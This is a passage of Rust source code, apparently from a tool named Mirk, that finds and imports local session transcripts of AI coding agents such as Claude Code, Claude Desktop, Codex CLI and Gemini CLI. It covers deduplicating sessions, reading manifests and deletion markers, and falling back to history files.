    fn has_some(&mut self, _found: &FoundSession) -> bool {
        false
    }

    /// The title that the stored session has from its source.
    fn title_of(&mut self, _found: &FoundSession) -> Option<String> {
        None
    }

    /// Whether these last messages of a session are stored as they are, so that the rest does not
    /// have to be read. The title can be empty: it is not known then. Returns the mark for it.
    fn has_end(&mut self, _end: ImportedAgentSession) -> Option<u64> {
        None
    }
}

/// Keeps everything in memory.
#[derive(Default)]
struct Collect(Vec<ImportedAgentSession>);

impl SessionSink for Collect {
    fn needs(&mut self, _: &FoundSession) -> bool {
        true
    }

    fn store(&mut self, session: ImportedAgentSession) -> Option<Option<u64>> {
        self.0.push(session);
        None
    }
}

/// Adds to a session what other files than its transcript say. They change on their own.
type Shape = Arc<dyn Fn(&mut ImportedAgentSession) + Send + Sync>;

/// A transcript to read. A scan returns the long ones, see [`read_long_transcript`].
#[derive(Clone)]
pub struct Transcript {
    file: TranscriptFile,
    shape: Shape,
}

impl Transcript {
    pub fn path(&self) -> &Path {
        &self.file.path
    }

    /// The session in it, as far as the name of the file tells that, or an empty text.
    pub fn session_id(&self) -> String {
        self.file.id_by_name()
    }
}

/// The id at the end of a transcript's name.
fn id_in_name(path: &Path) -> Option<&str> {
    let name = path.file_stem()?.to_str()?;
    let end = name.get(name.len().checked_sub(36)?..)?;
    looks_like_uuid(end).then_some(end)
}

/// One pass over the histories.
struct Scan<'a> {
    /// Transcripts that need not be read again. `None`: read all.
    known: Option<&'a KnownTranscripts>,
    /// Takes the long transcripts that have to be read. `None`: read them at once too.
    later: Option<Vec<Transcript>>,
    /// Agents of which a transcript is left for later whose session is not known.
    nameless: HashSet<ExternalAgentSource>,
    /// Open every transcript, whatever the store has.
    reads_all: bool,
    /// The same session can be in several places. The first one counts.
    seen: HashSet<(ExternalAgentSource, String)>,
    sink: &'a mut dyn SessionSink,
}

impl<'a> Scan<'a> {
    fn new(known: Option<&'a KnownTranscripts>, sink: &'a mut dyn SessionSink) -> Self {
        Self {
            known,
            later: None,
            nameless: HashSet::new(),
            reads_all: false,
            seen: HashSet::new(),
            sink,
        }
    }

    fn has(&self, source: ExternalAgentSource, id: &str) -> bool {
        self.seen.contains(&(source, id.to_string()))
    }

    /// Whether the prompt history of this agent can be used for sessions without a transcript. Their
    /// prompts have other keys there, so a chat that has both would show them twice.
    fn knows_all(&self, source: ExternalAgentSource) -> bool {
        !self.nameless.contains(&source)
    }

    fn ids_of(&self, source: ExternalAgentSource) -> HashSet<String> {
        let ids = self.seen.iter().filter(|(of, _)| *of == source);
        ids.map(|(_, id)| id.clone()).collect()
    }

    fn is_double(&self, session: &ImportedAgentSession) -> bool {
        let id = &session.external_session_id;
        self.has(session.source, id)
            // Claude Code keeps the sessions of the desktop app too.
            || (session.source == ExternalAgentSource::ClaudeApp
                && self.has(ExternalAgentSource::ClaudeCode, id))
    }

    fn note(&mut self, session: &ImportedAgentSession) {
        if !session.external_session_id.is_empty() {
            let id = session.external_session_id.clone();
            self.seen.insert((session.source, id));
        }
    }

    /// A session that is no transcript, with its messages. Returns whether it is the first one.
    fn offer_whole(&mut self, session: ImportedAgentSession) -> bool {
        if self.is_double(&session) {
            return false;
        }
        self.note(&session);
        let found = FoundSession {
            session,
            stored: None,
            title: None,
            is_new: true,
            is_long: false,
        };
        if self.sink.needs(&found) {
            self.sink.store(found.session);
        }
        true
    }

    /// Reads the transcript if somebody needs it. Returns how many of its lines are no JSON.
    fn offer(&mut self, transcript: Transcript) -> Result<usize, NoSession> {
        let Transcript { file, shape } = &transcript;
        if gentle_reading::is_stopped() {
            return Err(NoSession::Empty);
        }
        let known = self.known.map_or(Recalled::Unknown, |known| {
            known.recall(&file.path, file.stamp.as_ref())
        });
        let is_outdated = matches!(known, Recalled::Outdated(_));
        let (session, stored, title, is_new) = match known {
            Recalled::Known(known) => (known.session?, known.stored, known.title, false),
            Recalled::Outdated(known) => {
                let before = known.session.unwrap_or_else(|_| file.unread_session());
                (before, None, None, true)
            }
            Recalled::Unknown => (file.unread_session(), None, None, true),
        };
        let mut found = FoundSession {
            session,
            stored,
            title,
            is_new,
            is_long: file.is_long(),
        };
        shape(&mut found.session);
        let bad_lines = found.bad_lines;
        if self.is_double(&found) {
            return Ok(bad_lines);
        }
        let is_needed = self.sink.needs(&found);
        if is_needed && !is_outdated && self.is_stored_to_its_end(&transcript, &found) {
            self.note(&found);
            return Ok(bad_lines);
        }
        if !is_needed || (found.is_long && self.later.is_some()) {
            self.note(&found);
            if is_needed && found.external_session_id.is_empty() {
                self.nameless.insert(found.source);
            }
            if let Some(later) = self.later.as_mut().filter(|_| is_needed) {
                later.push(transcript);
            }
            return Ok(bad_lines);
        }
        self.read(&transcript)
    }

    /// A long transcript of which nothing is noted can still be in the store, from an earlier version
    /// of Mirk. Its last messages show that: a session is always stored as a whole.
    fn is_stored_to_its_end(&mut self, transcript: &Transcript, found: &FoundSession) -> bool {
        let Transcript { file, shape } = transcript;
        let (Some(known), Some(stamp)) = (self.known, &file.stamp) else {
            return false;
        };
        let is_claude = file.parser == TranscriptParser::Jsonl(ExternalAgentSource::ClaudeCode);
        let is_asked = is_claude && found.is_long && found.stored.is_none();
        if !is_asked || self.reads_all || !known.trusts_ends() || !self.sink.has_some(found) {
            return false;
        }
        let title = self.sink.title_of(found);
        let Ok(Some(end)) = read_claude_code_end(&file.path, title.as_deref()) else {
            return false;
        };
        let session = without_messages(&end);
        let mut end = end;
        shape(&mut end);
        let mut stored = StoredAs::new(&end, None);
        stored.mark = self.sink.has_end(end);
        if stored.mark.is_none() {
            return false;
        }
        // The time for the end tells little about the whole file: most of it is for opening it.
        known.remember(&file.path, stamp, Ok(&session), usual_cost(stamp.len));
        known.note_stored(&file.path, stamp, stored);
        true
    }

    fn read(&mut self, Transcript { file, shape }: &Transcript) -> Result<usize, NoSession> {
        let known = self.known.zip(file.stamp.as_ref());
        if let Some((known, _)) = known {
            known.count_read();
        }
        let begin = std::time::SystemTime::now();
        let (read, cost) = gentle_reading::timed(|| file.read_once());
        // A file that could not be read (in use, too large) is not remembered as empty.
        let read = read.map_err(|_| NoSession::Empty)?;
        if let Some((known, stamp)) = known {
            if known.has_newer(&file.path, stamp, begin) {
                return read.map(|session| session.bad_lines);
            }
            let session = read.as_ref().map_err(|why| *why);
            known.remember(&file.path, stamp, session, cost);
        }
        let is_codex = file.parser == TranscriptParser::Jsonl(ExternalAgentSource::CodexCli);
        if is_codex && matches!(read, Err(NoSession::Subagent)) {
            let id = file.id_by_name();
            self.sink.is_helper(ExternalAgentSource::CodexCli, &id);
        }
        let mut session = read?;
        let bad_lines = session.bad_lines;
        shape(&mut session);
        if !self.is_double(&session) {
            self.note(&session);
            let mut stored = StoredAs::new(&session, None);
            if let Some(mark) = self.sink.store(session) {
                stored.mark = mark;
                if let Some((known, stamp)) = known {
                    known.note_stored(&file.path, stamp, stored);
                }
            }
        }
        Ok(bad_lines)
    }
}

/// Reads one of the long transcripts that [`discover_local_sessions`] left for later, unless it is
/// not needed any more.
pub fn read_long_transcript(
    mut transcript: Transcript,
    known: &KnownTranscripts,
    sink: &mut dyn SessionSink,
) {
    // It may have grown meanwhile.
    transcript.file.look();
    let _ = Scan::new(Some(known), sink).offer(transcript);
}

/// The JSONL transcript of this agent at `path`. `subagents`: how many a Claude Code session has.
fn transcript_at(
    path: PathBuf,
    source: ExternalAgentSource,
    subagents: usize,
    gemini_projects: Option<Arc<HashMap<String, String>>>,
    shape: &Shape,
) -> Transcript {
    let context = match source {
        ExternalAgentSource::ClaudeCode => subagents.to_string(),
        ExternalAgentSource::GeminiCli => {
            let projects = gemini_projects.as_deref();
            format!("{:?}", resolve_gemini_project_context(&path, projects))
        }
        _ => String::new(),
    };
    let shape = if source == ExternalAgentSource::Antigravity {
        let path = path.clone();
        let shape: Shape = Arc::new(move |session| {
            // Antigravity notes this in another file, which changes on its own.
            let chat = antigravity_chat_of(&path);
            session.remote |= chat.remote;
            session.use_folder(chat.folder);
        });
        shape
    } else {
        Arc::clone(shape)
    };
    let mut file = TranscriptFile::new(path, TranscriptParser::Jsonl(source), context);
    file.gemini_projects = gemini_projects;
    Transcript { file, shape }
}

fn unshaped() -> Shape {
    Arc::new(|_| {})
}

fn default_folder_for(source: ExternalAgentSource) -> &'static str {
    match source {
        ExternalAgentSource::Antigravity => "antigravity-workspace",
        ExternalAgentSource::CodexCli => "codex-workspace",
        ExternalAgentSource::GeminiCli => "gemini-workspace",
        ExternalAgentSource::CursorIde => "cursor-workspace",
        _ => "imported-workspace",
    }
}

/// Scans a directory root for `.jsonl` transcripts from Claude Code, Codex CLI, Gemini CLI, or Antigravity.
pub fn scan_external_transcript_directory(
    root: &Path,
    source_hint: ExternalAgentSource,
) -> Vec<ImportedAgentSession> {
    scan_external_transcript_directory_with_report(root, source_hint, max_files_per_root()).0
}

/// Like [`scan_external_transcript_directory`] with an explicit file limit and a report. Sub-agent
/// files are filtered out FIRST, then the files are sorted by modification time (newest first) and
/// only then is the limit applied, so the most recent conversations are never the ones dropped.
pub fn scan_external_transcript_directory_with_report(
    root: &Path,
    source_hint: ExternalAgentSource,
    max_files: usize,
) -> (Vec<ImportedAgentSession>, ScanReport) {
    let mut found = Collect::default();
    let mut scan = Scan::new(None, &mut found);
    let (_, report) =
        scan_transcript_directory(root, source_hint, max_files, &unshaped(), &mut scan);
    (found.0, report)
}

/// The same without a limit, for conversations that are not to be in memory all at once.
pub fn read_transcript_directory(
    root: &Path,
    source_hint: ExternalAgentSource,
    sink: &mut dyn SessionSink,
) -> ScanReport {
    let mut scan = Scan::new(None, sink);
    scan_transcript_directory(root, source_hint, usize::MAX, &unshaped(), &mut scan).1
}

/// Returns how many conversations there are, and the report.
fn scan_transcript_directory(
    root: &Path,
    source_hint: ExternalAgentSource,
    max_files: usize,
    shape: &Shape,
    scan: &mut Scan<'_>,
) -> (usize, ScanReport) {
    let mut report = ScanReport::default();
    let mut found = TranscriptFiles::default();
    collect_jsonl_files(root, 0, 5, &mut found);
    let TranscriptFiles {
        mut files,
        subagents,
        is_partial,
    } = found;
    report.skipped_subagent_files = subagents.values().sum();
    files.retain(|(file, _)| {
        let is_full_dump = file
            .file_name()
            .is_some_and(|name| name == "transcript_full.jsonl");
        report.skipped_subagent_files += usize::from(is_full_dump);
        !is_full_dump
    });
    sort_newest_first(&mut files);
    // Codex moves the chats that are put away into another folder. The names of the files tell this,
    // also of those that are not read.
    if source_hint == ExternalAgentSource::CodexCli {
        let folder = root.file_name();
        let archived = folder.is_some_and(|name| name == "archived_sessions");
        report.apps.is_partial = is_partial;
        let ids = files.iter().filter_map(|(file, _)| id_in_name(file));
        report.apps.sessions = ids
            .map(|id| AppSession {
                id: id.to_string(),
                archived,
                part_of: None,
            })
            .collect();
    }
    if files.len() > max_files {
        report.truncated_by_limit = files.len() - max_files;
        files.truncate(max_files);
    }
    report.scanned_files = files.len();

    let gemini_projects = if source_hint == ExternalAgentSource::GeminiCli {
        root.parent().map(load_gemini_projects_map).map(Arc::new)
    } else {
        None
    };

    let mut sessions = 0;
    for (file, _) in files {
        let helpers = subagents.get(&file.with_extension("")).copied();
        let transcript = transcript_at(
            file,
            source_hint,
            helpers.unwrap_or(0),
            gemini_projects.clone(),
            shape,
        );
        match scan.offer(transcript) {
            Ok(bad_lines) => {
                report.bad_lines += bad_lines;
                sessions += 1;
            }
            // Only its content shows this, so it was not left out before.
            Err(NoSession::Subagent) => {
                report.scanned_files -= 1;
                report.skipped_subagent_files += 1;
            }
            Err(NoSession::Empty) => report.unreadable_or_empty_files += 1,
        }
    }
    (sessions, report)
}

fn collect_json_chat_files(dir: &Path, depth: usize, max_depth: usize, out: &mut Vec<PathBuf>) {
    if depth > max_depth {
        return;
    }
    let Ok(entries) = std::fs::read_dir(dir) else {
        return;
    };
    for entry in entries.filter_map(|e| e.ok()) {
        let p = entry.path();
        if is_folder(&entry) {
            collect_json_chat_files(&p, depth + 1, max_depth, out);
        } else if p.extension().and_then(|x| x.to_str()) == Some("json") {
            if let Some(name) = p.file_name().and_then(|s| s.to_str()) {
                if name.starts_with("session-") || name.contains("chat") {
                    out.push(p);
                }
            }
        }
    }
}

fn push_unique_dir(out: &mut Vec<PathBuf>, candidate: PathBuf) {
    if !candidate.as_os_str().is_empty() && !out.contains(&candidate) {
        out.push(candidate);
    }
}

/// Discovers primary user home plus cross-mounted Windows user profiles when running inside WSL
/// (`/mnt/c/Users/<Name>`), skipping system/template accounts.
fn candidate_user_homes(primary_home: &Path) -> Vec<PathBuf> {
    let mut homes = vec![primary_home.to_path_buf()];
    let wsl_users = Path::new("/mnt/c/Users");
    if wsl_users.is_dir() {
        if let Ok(entries) = std::fs::read_dir(wsl_users) {
            for e in entries.filter_map(|e| e.ok()) {
                let p = e.path();
                if !p.is_dir() {
                    continue;
                }
                let Some(name) = p.file_name().and_then(|s| s.to_str()) else {
                    continue;
                };
                if matches!(
                    name,
                    "Public" | "Default" | "Default User" | "All Users" | "WDAGUtilityAccount"
                ) || name.starts_with('.')
                {
                    continue;
                }
                push_unique_dir(&mut homes, p);
            }
        }
    }
    homes
}

fn candidate_roaming_appdatas(homes: &[PathBuf]) -> Vec<PathBuf> {
    let mut out = Vec::new();
    if let Some(a) = std::env::var_os("APPDATA").map(PathBuf::from) {
        push_unique_dir(&mut out, a);
    }
    if let Some(x) = std::env::var_os("XDG_CONFIG_HOME").map(PathBuf::from) {
        push_unique_dir(&mut out, x);
    }
    for h in homes {
        push_unique_dir(&mut out, h.join("AppData/Roaming"));
        push_unique_dir(&mut out, h.join("Library/Application Support"));
        push_unique_dir(&mut out, h.join(".config"));
    }
    out
}

fn candidate_local_appdatas(homes: &[PathBuf]) -> Vec<PathBuf> {
    let mut out = Vec::new();
    if let Some(l) = std::env::var_os("LOCALAPPDATA").map(PathBuf::from) {
        push_unique_dir(&mut out, l);
    }
    if let Some(x) = std::env::var_os("XDG_DATA_HOME").map(PathBuf::from) {
        push_unique_dir(&mut out, x);
    }
    for h in homes {
        push_unique_dir(&mut out, h.join("AppData/Local"));
        push_unique_dir(&mut out, h.join("Library/Application Support"));
        push_unique_dir(&mut out, h.join(".local/share"));
    }
    out
}

/// Expands Windows Store MSIX packaged app roots matching `<LocalAppData>/Packages/<prefix>_*/LocalCache/Roaming/<subpath>`
/// as well as Claude's newer MSIX `<LocalAppData>/Claude-Data/claude_*` container.
fn expand_msix_roaming_roots(
    local_appdatas: &[PathBuf],
    pkg_prefix: &str,
    subpath: &str,
) -> Vec<PathBuf> {
    let mut out = Vec::new();
    for local in local_appdatas {
        let pkgs = local.join("Packages");
        if let Ok(entries) = std::fs::read_dir(&pkgs) {
            for e in entries.filter_map(|e| e.ok()) {
                let p = e.path();
                if !p.is_dir() {
                    continue;
                }
                if let Some(name) = p.file_name().and_then(|s| s.to_str()) {
                    if name.starts_with(pkg_prefix) {
                        let roaming = p.join("LocalCache/Roaming").join(subpath);
                        if roaming.exists() {
                            push_unique_dir(&mut out, roaming);
                        }
                        let local_cache = p.join("LocalCache/Local").join(subpath);
                        if local_cache.exists() {
                            push_unique_dir(&mut out, local_cache);
                        }
                    }
                }
            }
        }
        if pkg_prefix == "Claude_" {
            let claude_data = local.join("Claude-Data");
            if let Ok(entries) = std::fs::read_dir(&claude_data) {
                for e in entries.filter_map(|e| e.ok()) {
                    let p = e.path();
                    if p.is_dir() {
                        push_unique_dir(&mut out, p);
                    }
                }
            }
        }
    }
    out
}

fn epoch_to_rfc3339(val: &Value) -> Option<String> {
    if let Some(s) = val.as_str() {
        return normalize_timestamp(s).or_else(|| Some(s.to_string()));
    }
    let n = val.as_i64().or_else(|| val.as_f64().map(|f| f as i64))?;
    // Distinguish milliseconds (> 10^11) from seconds
    let (secs, nsecs) = if n > 100_000_000_000 {
        (n / 1000, ((n % 1000).unsigned_abs() as u32) * 1_000_000)
    } else if n > 0 {
        (n, 0)
    } else {
        return None;
    };
    chrono::DateTime::<chrono::Utc>::from_timestamp(secs, nsecs).map(|d| d.to_rfc3339())
}

/// Returns whether every folder could be read.
fn collect_claude_desktop_manifests(
    dir: &Path,
    depth: usize,
    max_depth: usize,
    out: &mut Vec<PathBuf>,
) -> bool {
    if depth > max_depth {
        return true;
    }
    let entries = match std::fs::read_dir(dir) {
        Ok(entries) => entries,
        Err(err) => return err.kind() == std::io::ErrorKind::NotFound,
    };
    let mut is_whole = true;
    for e in entries {
        let Ok(e) = e else {
            is_whole = false;
            continue;
        };
        let p = e.path();
        if is_folder(&e) {
            let name = p.file_name().and_then(|s| s.to_str()).unwrap_or("");
            // Do not recurse into `<session>/uploads`, `outputs`, `.claude`, or `subagents` when hunting manifests
            if matches!(
                name,
                ".claude" | "uploads" | "outputs" | "subagents" | "node_modules"
            ) || name.starts_with("local_")
            {
                continue;
            }
            is_whole &= collect_claude_desktop_manifests(&p, depth + 1, max_depth, out);
        } else if p.extension().and_then(|x| x.to_str()) == Some("json") {
            if let Some(fname) = p.file_name().and_then(|s| s.to_str()) {
                if fname.starts_with("local_") {
                    out.push(p);
                }
            }
        }
    }
    is_whole
}

/// Parses a Claude Desktop Cowork `audit.jsonl` fallback log when `.claude/projects/*.jsonl` is absent.
fn parse_claude_cowork_audit_jsonl(path: &Path) -> Option<Vec<ImportedTurn>> {
    let raw = read_transcript_lossy(path).ok()?;
    if let Ok(Some(sess)) = parse_claude_code_jsonl_str(path, &raw) {
        if !sess.turns.is_empty() {
            return Some(sess.turns);
        }
    }
    let mut turns = Vec::new();
    for line in raw.lines().filter(|l| !l.trim().is_empty()) {
        let Ok(v) = serde_json::from_str::<Value>(line) else {
            continue;
        };
        let role_raw = v
            .get("role")
            .or_else(|| v.get("type"))
            .or_else(|| v.get("actor"))
            .or_else(|| v.get("event"))
            .and_then(Value::as_str)
            .unwrap_or("");
        let role = match role_raw {
            "user" | "human" | "user_message" | "prompt" => "user",
            "assistant" | "agent" | "assistant_message" | "response" => "assistant",
            _ => continue,
        };
        let txt = raw_message_text(&v);
        let txt = if txt.trim().is_empty() {
            v.get("message")
                .and_then(|m| {
                    m.as_str()
                        .map(ToString::to_string)
                        .or_else(|| Some(raw_message_text(m)))
                })
                .unwrap_or_default()
        } else {
            txt
        };
        let cleaned = txt.trim();
        if cleaned.is_empty() || is_claude_plumbing(cleaned) {
            continue;
        }
        turns.push(ImportedTurn {
            role: role.to_string(),
            content: redact_sensitive_text(cleaned),
            model_hint: v
                .get("model")
                .and_then(Value::as_str)
                .map(ToString::to_string),
            tool_actions: Vec::new(),
            timestamp: v
                .get("timestamp")
                .or_else(|| v.get("createdAt"))
                .and_then(epoch_to_rfc3339),
            key: v
                .get("uuid")
                .or_else(|| v.get("id"))
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
                .map(|id| format!("cda:{id}")),
        });
    }
    (!turns.is_empty()).then_some(turns)
}

/// Discovers Claude Desktop sessions from `claude-code-sessions` (Code tab) and
/// `local-agent-mode-sessions` (Cowork tab) without requiring any ZIP/JSON export.
pub fn discover_claude_desktop_sessions(
    claude_app_root: &Path,
    max_files: usize,
) -> (Vec<ImportedAgentSession>, ScanReport) {
    let mut found = Collect::default();
    let mut scan = Scan::new(None, &mut found);
    let report = scan_claude_desktop(claude_app_root, max_files, &unshaped(), &mut scan);
    (found.0, report)
}

/// What the manifest of a Claude Desktop session says about it.
struct DesktopManifest {
    title: Option<String>,
    cwd: Option<String>,
    cli_session_id: Option<String>,
    session_id: String,
    is_cowork: bool,
}

impl DesktopManifest {
    fn shape(&self, session: &mut ImportedAgentSession, is_audit: bool) {
        session.source = ExternalAgentSource::ClaudeApp;
        if is_audit {
            let id = self.cli_session_id.as_ref().unwrap_or(&self.session_id);
            session.external_session_id.clone_from(id);
            session.folder = if self.is_cowork {
                "Claude Desktop (Cowork)".to_string()
            } else {
                "Claude Desktop".to_string()
            };
        }
        session.use_folder(self.cwd.clone());
        if let Some(title) = &self.title {
            session.title.clone_from(title);
        }
        let id = self.cli_session_id.as_ref();
        if let Some(id) = id.filter(|id| is_safe_resume_id(id)) {
            session.resume_cmd = Some(format!("claude --resume {id}"));
        }
    }
}

/// A chat of the Claude app, from its manifest.
struct ClaudeAppChat {
    id: String,
    /// The session in which it goes on.
    session: String,
    /// Those that the app left behind in favour of a new one.
    earlier: Vec<String>,
    /// The chat that it is a copy of.
    original: Option<String>,
    archived: bool,
}

impl ClaudeAppChat {
    fn of(meta: &Value, id: &str) -> Self {
        let text = |key: &str| meta[key].as_str().filter(|text| !text.is_empty());
        let mut earlier = Vec::new();
        for key in ["priorCliSessionIds", "givenUpCliSessionIds"] {
            let ids = meta[key].as_array().into_iter().flatten();
            for id in ids.filter_map(Value::as_str) {
                if !earlier.iter().any(|known| known == id) {
                    earlier.push(id.to_string());
                }
            }
        }
        // Between two sessions the app names none.
        let session = text("cliSessionId")
            .map(ToString::to_string)
            .or_else(|| earlier.last().cloned());
        Self {
            id: id.to_string(),
            session: session.unwrap_or_else(|| id.to_string()),
            earlier,
            original: text("forkedFromSessionId").map(ToString::to_string),
            archived: meta["isArchived"] == true,
        }
    }
}

/// The sessions of these chats, the newest first. Each one is named once.
fn claude_app_sessions(chats: &[ClaudeAppChat]) -> Vec<AppSession> {
    let session_of: HashMap<&str, &str> = chats
        .iter()
        .map(|chat| (chat.id.as_str(), chat.session.as_str()))
        .collect();
    let mut named = HashSet::new();
    let mut sessions = Vec::new();
    for chat in chats
        .iter()
        .filter(|chat| named.insert(chat.session.as_str()))
    {
        let original = chat.original.as_deref();
        let original = original.and_then(|id| session_of.get(id).copied());
        let original = original.filter(|session| *session != chat.session);
        sessions.push(AppSession {
            id: chat.session.clone(),
            archived: chat.archived,
            part_of: original.map(|session| AppPart::Branch(session.to_string())),
        });
    }
    for chat in chats {
        for id in &chat.earlier {
            if named.insert(id) {
                sessions.push(AppSession {
                    id: id.clone(),
                    archived: chat.archived,
                    part_of: Some(AppPart::Earlier(chat.session.clone())),
                });
            }
        }
    }
    sessions
}

fn scan_claude_desktop(
    claude_app_root: &Path,
    max_files: usize,
    shape: &Shape,
    scan: &mut Scan<'_>,
) -> ScanReport {
    let mut report = ScanReport::default();

    for tab_dir_name in ["claude-code-sessions", "local-agent-mode-sessions"] {
        let tab_root = claude_app_root.join(tab_dir_name);
        if !tab_root.is_dir() {
            continue;
        }
        let is_cowork = tab_dir_name == "local-agent-mode-sessions";
        let mut manifests = Vec::new();
        let is_whole = collect_claude_desktop_manifests(&tab_root, 0, 4, &mut manifests);
        report.apps.is_partial |= !is_whole;
        let mut timed: Vec<(PathBuf, std::time::SystemTime)> = manifests
            .into_iter()
            .map(|p| {
                let m = file_mtime(&p);
                (p, m)
            })
            .collect();
        sort_newest_first(&mut timed);
        if timed.len() > max_files {
            report.truncated_by_limit += timed.len() - max_files;
            report.apps.is_partial = true;
            timed.truncate(max_files);
        }

        let mut app_chats = Vec::new();
        let mut tab_count = 0usize;
        for (manifest_path, mtime) in timed {
            report.scanned_files += 1;
            let Some(parent) = manifest_path.parent() else {
                continue;
            };
            let stem = manifest_path
                .file_stem()
                .and_then(|s| s.to_str())
                .unwrap_or("");
            let bare_id = stem.strip_prefix("local_").unwrap_or(stem);

            // Respect Claude Desktop deletion tombstones (`deleted_<id>` or `deleted_local_<id>`)
            if parent.join(format!("deleted_{bare_id}")).exists()
                || parent.join(format!("deleted_{stem}")).exists()
                || parent.join(format!("deleted_{bare_id}.json")).exists()
            {
                continue;
            }

            let Ok(raw_manifest) = read_transcript_lossy(&manifest_path) else {
                report.apps.is_partial = true;
                report.unreadable_or_empty_files += 1;
                continue;
            };
            // Guard against null-byte (`0x00`) corrupted manifests left by force-quit / crash mid-flush
            let trimmed_manifest =
                raw_manifest.trim_matches(|c: char| c.is_whitespace() || c == '\0');
            if trimmed_manifest.is_empty() {
                report.apps.is_partial = true;
                report.unreadable_or_empty_files += 1;
                continue;
            }
            let Ok(meta) = serde_json::from_str::<Value>(trimmed_manifest) else {
                report.apps.is_partial = true;
                report.unreadable_or_empty_files += 1;
                continue;
            };

            let session_id = meta
                .get("sessionId")
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
                .unwrap_or(stem)
                .to_string();
            app_chats.push(ClaudeAppChat::of(&meta, &session_id));
            let cli_sid = meta
                .get("cliSessionId")
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
                .map(ToString::to_string);
            let manifest_title = ["title", "name", "summary"]
                .iter()
                .find_map(|k| meta.get(*k).and_then(Value::as_str))
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .map(|s| s.chars().take(80).collect::<String>());
            let manifest_cwd = meta
                .get("cwd")
                .or_else(|| meta.get("projectPath"))
                .or_else(|| meta.get("workingDirectory"))
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
                .map(ToString::to_string)
                .or_else(|| {
                    meta.get("userSelectedFolders")
                        .and_then(Value::as_array)
                        .and_then(|a| a.first())
                        .and_then(Value::as_str)
                        .filter(|s| !s.is_empty())
                        .map(ToString::to_string)
                });
            let manifest_model = meta
                .get("model")
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
                .map(ToString::to_string);
            let manifest_ts = meta
                .get("lastActivityAt")
                .or_else(|| meta.get("updatedAt"))
                .or_else(|| meta.get("createdAt"))
                .and_then(epoch_to_rfc3339)
                .or_else(|| mtime_rfc3339(mtime));

            // Candidate sibling directories holding `.claude/projects/*/*.jsonl` or `audit.jsonl`
            let mut candidate_dirs = vec![parent.join(&session_id), parent.join(stem)];
            if !bare_id.is_empty() {
                candidate_dirs.push(parent.join(bare_id));
            }
            if let Some(ref c_id) = cli_sid {
                candidate_dirs.push(parent.join(c_id));
            }

            // The manifest shapes the session too: a changed one counts as a changed transcript.
            let manifest_stamp = format!(
                "{mtime:?} {}",
                hex::encode(sha2::Sha256::digest(trimmed_manifest.as_bytes()))
            );
            let manifest = Arc::new(DesktopManifest {
                title: manifest_title,
                cwd: manifest_cwd,
                cli_session_id: cli_sid,
                session_id,
                is_cowork,
            });
            let transcript = |path: PathBuf, parser: TranscriptParser| {
                let context = format!("{} {manifest_stamp}", claude_subagent_files(&path));
                let mut file = TranscriptFile::new(path, parser, context);
                file.fallback_time = manifest_ts.clone();
                file.fallback_model = manifest_model.clone();
                let (manifest, shape) = (Arc::clone(&manifest), Arc::clone(shape));
                let is_audit = parser == TranscriptParser::CoworkAudit;
                Transcript {
                    file,
                    shape: Arc::new(move |session| {
                        manifest.shape(session, is_audit);
                        shape(session);
                    }),
                }
            };

            let mut bad_lines = None;
            for sdir in candidate_dirs {
                if !sdir.is_dir() {
                    continue;
                }
                let mut nested = TranscriptFiles::default();
                collect_jsonl_files(&sdir.join(".claude/projects"), 0, 3, &mut nested);
                let newest = nested.files.into_iter().map(|(path, _)| path);
                if let Some(path) = newest.max_by_key(|p| file_mtime(p)) {
                    let parser = TranscriptParser::Jsonl(ExternalAgentSource::ClaudeCode);
                    bad_lines = scan.offer(transcript(path, parser)).ok();
                    if bad_lines.is_some() {
                        break;
                    }
                }
                let audit = sdir.join("audit.jsonl");
                if audit.is_file() {
                    let audit = transcript(audit, TranscriptParser::CoworkAudit);
                    bad_lines = scan.offer(audit).ok();
                    if bad_lines.is_some() {
                        break;
                    }
                }
            }
            match bad_lines {
                Some(bad_lines) => {
                    report.bad_lines += bad_lines;
                    tab_count += 1;
                }
                None => report.unreadable_or_empty_files += 1,
            }
        }
        report.apps.sessions.extend(claude_app_sessions(&app_chats));
        report.note_source(ExternalAgentSource::ClaudeApp, &tab_root, true, tab_count);
    }

    report
}

/// Fallback recovery from `~/.claude/history.jsonl` for Claude Code sessions whose `projects/`
/// transcript expired past `cleanupPeriodDays` (30 days default).
fn parse_claude_history_jsonl_fallback(
    history_file: &Path,
    existing_ids: &HashSet<String>,
) -> Vec<ImportedAgentSession> {
    let Ok(raw) = read_transcript_lossy(history_file) else {
        return Vec::new();
    };
    let mut grouped: Vec<(String, Option<String>, Vec<ImportedTurn>)> = Vec::new();
    let mut index_by_sid: HashMap<String, usize> = HashMap::new();

    for line in raw.lines().filter(|l| !l.trim().is_empty()) {
        let Ok(v) = serde_json::from_str::<Value>(line) else {
            continue;
        };
        let Some(sid) = v
            .get("sessionId")
            .or_else(|| v.get("session_id"))
            .and_then(Value::as_str)
            .filter(|s| !s.is_empty())
        else {
            continue;
        };
        if existing_ids.contains(sid) {
            continue;
        }
        let Some(display) = v
            .get("display")
            .or_else(|| v.get("prompt"))
            .or_else(|| v.get("text"))
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|s| !s.is_empty() && !s.starts_with('/') && !is_claude_plumbing(s))
        else {
            continue;
        };
        let proj = v
            .get("project")
            .or_else(|| v.get("cwd"))
            .and_then(Value::as_str)
            .filter(|s| !s.is_empty())
            .map(ToString::to_string);
        let ts = v.get("timestamp").and_then(epoch_to_rfc3339);
        let idx = *index_by_sid.entry(sid.to_string()).or_insert_with(|| {
            let i = grouped.len();
            grouped.push((sid.to_string(), proj.clone(), Vec::new()));
            i
        });
        if grouped[idx].1.is_none() && proj.is_some() {
            grouped[idx].1 = proj;
        }
        grouped[idx].2.push(ImportedTurn {
            role: "user".to_string(),
            content: redact_sensitive_text(display),
            model_hint: None,
            tool_actions: Vec::new(),
            timestamp: ts,
            key: None,
        });
    }

    grouped
        .into_iter()
        .filter(|(_, _, turns)| !turns.is_empty())
        .map(|(sid, proj, turns)| {
            let folder = proj
                .as_deref()
                .and_then(last_path_segment)
                .unwrap_or_else(|| "claude-history".to_string());
            let title = title_from_text(&turns[0].content);
            ImportedAgentSession {
                source: ExternalAgentSource::ClaudeCode,
                resume_cmd: is_safe_resume_id(&sid).then(|| format!("claude --resume {sid}")),
                external_session_id: sid,
                folder,
                working_dir: proj,
                title: if title.is_empty() {
                    "Claude Code session".to_string()
